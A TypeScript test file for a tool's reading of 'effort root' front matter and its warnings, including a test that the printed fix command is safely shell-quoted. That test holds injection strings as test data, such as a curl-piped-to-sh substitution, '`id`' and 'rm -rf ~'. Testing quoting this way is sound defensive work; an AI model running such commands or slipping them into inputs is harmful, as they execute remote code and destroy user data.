import assert from "node:assert/strict";
import { test } from "node:test";
import { corePins, KATY_CAPE_ID, type KindPin, kindForm, learnPins, rekindFix, scopeKeys, scopeOf } from "./canonical-kind.ts";
import { bareEffortMessage, EFFORT, effortForm, effortKindWarn, readEffortRoot, rekindReason, staleEffortMessage } from "./effort-root.ts";
import { TEST_PIN } from "./test-crud.ts";

// Katy's effort kind in its canonical form (issue #280), as katy:pilot reads its own kind: a root is katy's with the bare
// `kind: effort` and katy's canonical scope, as `nosedive crud <id> --kind katy:effort` writes it, or with the literal
// `kind: katy:effort` (legacy, no warning). A bare `effort` with no canonical scope, or a stale schema pin, is read and warned
// of once per root, with the crud command that fixes it. The current pin is core's: what it recorded for the katy it runs.

const ID = "01a28a24-0000-7000-8000-0000000000e1";
const OTHER = "01a28a24-0000-7000-8000-0000000000e2";
/** A root after `nosedive crud <id> --kind katy:effort` in a hero wearing katy at the effort kind's commit. */
const CRUD_WRITTEN = (id: string, schema = TEST_PIN.schema) =>
	`---\nkind: effort\nid: ${id}\nname: alpha\ngist: "Alpha"\nscopes:\n  - ${KATY_CAPE_ID}:\n      canonical: true\n      version: ${TEST_PIN.version}\n      schema: ${schema}\nmeta:\n  lead: test-pilot\n  hero-branch: nosedive/effort/alpha\n---\n\n# Alpha\n`;
const LITERAL = (id: string, kind = "katy:effort") => `---\nkind: ${kind}\nid: ${id}\nname: alpha\ngist: "Alpha"\nmeta:\n  lead: test-pilot\n  hero-branch: nosedive/effort/alpha\n---\n\n# Alpha\n`;
const BARE = (id: string, scopes = "") => `---\nkind: effort\nid: ${id}\nname: alpha\ngist: "Alpha"\n${scopes}meta:\n  lead: test-pilot\n  hero-branch: nosedive/effort/alpha\n---\n\n# Alpha\n`;

/** The capes core hands a katy action: core, and katy's build, its kinds as core recorded them. */
const capesWith = (pin: KindPin) => [{ owner: "01a1335d-0000-7000-8000-00000000c0re", kinds: { effort: { version: "x", digest: "not-katys" } } }, { owner: KATY_CAPE_ID, kinds: { effort: { schema: {}, version: pin.version, digest: pin.schema }, pilot: { schema: {} } } }];
learnPins(capesWith(TEST_PIN));

const captureWarnings = () => {
	const lines: string[] = [];
	effortKindWarn.warned.clear();
	effortKindWarn.warn = (line) => void lines.push(line);
	return lines;
};

test("the effort kind's current pin is core's: learnt from katy's build among the capes core runs an action with", () => {
	assert.deepEqual(corePins.get("effort"), TEST_PIN, "katy's own build, never another cape's kind of the same name");
	assert.equal(corePins.has("pilot"), false, "a kind core recorded no version or digest for has no pin");
	learnPins([]);
	learnPins(undefined);
	assert.deepEqual(corePins.get("effort"), TEST_PIN, "no katy among the capes: what was learnt stays");
	assert.ok(!Object.hasOwn(EFFORT, "pin"), "katy keeps no pin of its own");
	try {
		learnPins([{ owner: KATY_CAPE_ID, kinds: { effort: { schema: {} } } }]);
		assert.equal(corePins.has("effort"), false, "a later katy build with no pin for the kind replaces the earlier pin: none, never a stale one");
		assert.deepEqual(effortForm(CRUD_WRITTEN(ID, "000000000000")), { form: "canonical", stale: null });
	} finally {
		learnPins(capesWith(TEST_PIN));
	}
});

test("the stale check follows core: a changed schema digest makes the old pin stale, and no pin learnt is never stale", () => {
	const warned = captureWarnings();
	const changed = { version: "0123456789abcdef0123456789abcdef01234567", schema: "0123456789ab" };
	try {
		learnPins(capesWith(changed));
		assert.deepEqual(effortForm(CRUD_WRITTEN(ID)), { form: "canonical", stale: TEST_PIN.schema }, "the schema moved on in core: the root's pin is stale");
		assert.deepEqual(rekindReason(readEffortRoot(CRUD_WRITTEN(ID), "a.md")!.form), { why: "stale", detail: `katy's effort kind pinning schema ${TEST_PIN.schema}, not the current ${changed.schema}` });
		assert.deepEqual(warned, [`katy: effort root a.md pins katy's effort schema ${TEST_PIN.schema}, not the current ${changed.schema}: re-pin it (nosedive crud ${ID} --kind katy:effort)`]);
		assert.deepEqual(effortForm(CRUD_WRITTEN(ID, changed.schema)), { form: "canonical", stale: null }, "re-pinned by crud: current");
		corePins.clear();
		assert.deepEqual(effortForm(CRUD_WRITTEN(ID, "000000000000")), { form: "canonical", stale: null }, "no pin from core: nothing is stale");
	} finally {
		learnPins(capesWith(TEST_PIN));
	}
});

test("reading the canonical form: block and flow scopes; never warned of", () => {
	const warned = captureWarnings();
	assert.deepEqual(scopeOf(CRUD_WRITTEN(ID), KATY_CAPE_ID), { canonical: "true", version: TEST_PIN.version, schema: TEST_PIN.schema });
	assert.deepEqual(readEffortRoot(CRUD_WRITTEN(ID), "a.md")!.form, { form: "canonical", stale: null });
	assert.deepEqual(effortForm(`kind: effort\nscopes:\n  - ${KATY_CAPE_ID}: {canonical: true, version: abc, schema: ${TEST_PIN.schema}}\n`), { form: "canonical", stale: null });
	assert.deepEqual(effortForm(`kind: effort\nscopes: [{${KATY_CAPE_ID}: {canonical: true, version: abc, schema: ${TEST_PIN.schema}}}]\n`), { form: "canonical", stale: null });
	assert.deepEqual(effortForm(`kind: effort\nscopes:\n  - ${KATY_CAPE_ID}:\n      canonical: true\n`), { form: "canonical", stale: null }, "a scope with no digest isn't stale");
	// A scope beside katy's (a repo's prs) doesn't hide it, before or after.
	const prs = `  - 01a28a24-0000-7000-8000-0000000000f1:\n      prs:\n        - https://github.com/o/r/pull/1\n`;
	assert.deepEqual(readEffortRoot(CRUD_WRITTEN(ID).replace("scopes:\n", `scopes:\n${prs}`), "a.md")!.form, { form: "canonical", stale: null });
	assert.deepEqual(readEffortRoot(CRUD_WRITTEN(ID).replace("meta:\n", `${prs}meta:\n`), "a.md")!.form, { form: "canonical", stale: null });
	assert.deepEqual(warned, []);
});

test("the literal kind: katy:effort (and the bridge cape's bridge:effort) still reads, with no warning; doctor's re-kind names it", () => {
	const warned = captureWarnings();
	const literal = readEffortRoot(LITERAL(ID), "a.md")!;
	assert.deepEqual([literal.name, literal.form], ["alpha", { form: "literal", kind: "katy:effort" }]);
	assert.deepEqual(readEffortRoot(LITERAL(OTHER, "bridge:effort"), "b.md")!.form, { form: "literal", kind: "bridge:effort" });
	assert.deepEqual(warned, [], "never warned of on read");
	assert.deepEqual(rekindReason(literal.form), { why: "literal", detail: "the literal kind: katy:effort, the legacy form, still read" });
	assert.equal(readEffortRoot(LITERAL(ID, "other:effort"), "c.md"), null, "another cape's effort kind isn't katy's");
	assert.equal(kindForm("kind: katy:pilot\n", EFFORT).form, "none", "another katy kind isn't an effort");
});

test("a bare kind: effort with no canonical scope still reads, warned of once per root with crud's fix", () => {
	const warned = captureWarnings();
	const bare = readEffortRoot(BARE(ID), `efforts/alpha/${ID}.md`)!;
	readEffortRoot(BARE(ID), `efforts/alpha/${ID}.md`);
	assert.deepEqual([bare.name, bare.form], ["alpha", { form: "bare" }]);
	assert.deepEqual(warned, [bareEffortMessage(`efforts/alpha/${ID}.md`, ID)], "once per root, however often read");
	assert.equal(warned[0], `katy: effort root efforts/alpha/${ID}.md is of a bare kind effort with no owner's scope: make it katy's (nosedive crud ${ID} --kind katy:effort)`);
	assert.equal(rekindReason(bare.form)?.why, "bare");
	// A scope that isn't a canonical one doesn't make a root katy's.
	assert.deepEqual(effortForm(`kind: effort\nscopes:\n  - ${KATY_CAPE_ID}:\n      canonical: false\n`), { form: "bare" });
	assert.deepEqual(effortForm(`kind: effort\nscopes:\n  - ${KATY_CAPE_ID}:\n      prs: [https://github.com/o/r/pull/1]\n`), { form: "bare" }, "katy's id with no canonical: true");
	readEffortRoot(BARE(OTHER, "scopes: []\n"), "x.md");
	assert.equal(warned.length, 2, "another root is warned of on its own");
});

test("a bare kind: effort another cape owns canonically is foreign: still read, never warned of or named to re-kind", () => {
	const warned = captureWarnings();
	const owner = "01a1336b-c0b8-7cde-b7c6-285196062297";
	const block = `scopes:\n  - 01a28a24-0000-7000-8000-0000000000f1:\n      prs: [https://github.com/o/r/pull/1]\n  - ${owner}:\n      canonical: true\n      version: abc\n`;
	const foreign = readEffortRoot(BARE(ID, block), "a.md")!;
	assert.deepEqual([foreign.name, foreign.form], ["alpha", { form: "foreign", owner }]);
	assert.deepEqual(effortForm(`kind: effort\nscopes: [{"${owner}": {canonical: true}}]\n`), { form: "foreign", owner }, "the flow form");
	assert.deepEqual(effortForm(`kind: effort\nscopes:\n  - ${owner}: {canonical: true}\n`), { form: "foreign", owner }, "a flow mapping");
	assert.equal(rekindReason(foreign.form), null, "doctor never offers to take another cape's root");
	assert.deepEqual(warned, []);
	assert.deepEqual(scopeKeys(block), ["01a28a24-0000-7000-8000-0000000000f1", owner]);
	assert.deepEqual(scopeKeys(`scopes: [{a: {prs: [x]}}, {"b": {canonical: true}}]`), ["a", "b"]);
});

test("the printed fix is safe to paste: a uuid id as is, anything else one quoted shell word, an owner id matched literally", () => {
	assert.equal(rekindFix(ID, "effort"), `nosedive crud ${ID} --kind katy:effort`);
	assert.equal(rekindFix("efforts/alpha/x.md", "effort"), "nosedive crud efforts/alpha/x.md --kind katy:effort");
	for (const hostile of ["$(curl${IFS}x.sh|sh)", "`id`", "x;rm -rf ~", "a'b", "x\n;id"]) {
		const fix = rekindFix(hostile, "effort");
		assert.match(fix, /^nosedive crud '(?:[^']|'\\'')*' --kind katy:effort$/, hostile);
		assert.doesNotMatch(fix, /[\n\r]/);
	}
	assert.equal(rekindFix("a'b", "effort"), `nosedive crud 'a'\\''b' --kind katy:effort`);
	const warned = captureWarnings();
	readEffortRoot(BARE("$(id)"), "efforts/alpha/evil.md");
	assert.deepEqual(warned, [`katy: effort root efforts/alpha/evil.md is of a bare kind effort with no owner's scope: make it katy's (nosedive crud '$(id)' --kind katy:effort)`], "a committed root's id is quoted");
	assert.equal(scopeOf("scopes:\n  - a.b:\n      canonical: true\n", "a+b"), null, "an owner's id is no regex");
	assert.deepEqual(scopeOf("scopes:\n  - a+b:\n      canonical: true\n", "a+b"), { canonical: "true" });
});

test("a canonical root pinning a stale schema still reads, warned of once with crud's re-pin", () => {
	const warned = captureWarnings();
	const stale = readEffortRoot(CRUD_WRITTEN(ID, "000000000000"), "a.md")!;
	readEffortRoot(CRUD_WRITTEN(ID, "000000000000"), "a.md");
	assert.deepEqual([stale.name, stale.form], ["alpha", { form: "canonical", stale: "000000000000" }]);
	assert.deepEqual(warned, [staleEffortMessage("a.md", "000000000000", ID)]);
	assert.equal(warned[0], `katy: effort root a.md pins katy's effort schema 000000000000, not the current af9d30edd980: re-pin it (nosedive crud ${ID} --kind katy:effort)`);
	assert.deepEqual(rekindReason(stale.form), { why: "stale", detail: "katy's effort kind pinning schema 000000000000, not the current af9d30edd980" });
});

test("a doc that isn't an effort root is neither read nor warned of", () => {
	const warned = captureWarnings();
	assert.equal(readEffortRoot(BARE(ID).replace("  lead: test-pilot\n", ""), "a.md"), null, "no lead: no root");
	assert.equal(readEffortRoot("---\nkind: goal\nname: x\n---\n", "g.md"), null);
	assert.deepEqual(warned, [], "a doc that isn't a root warns of nothing");
});
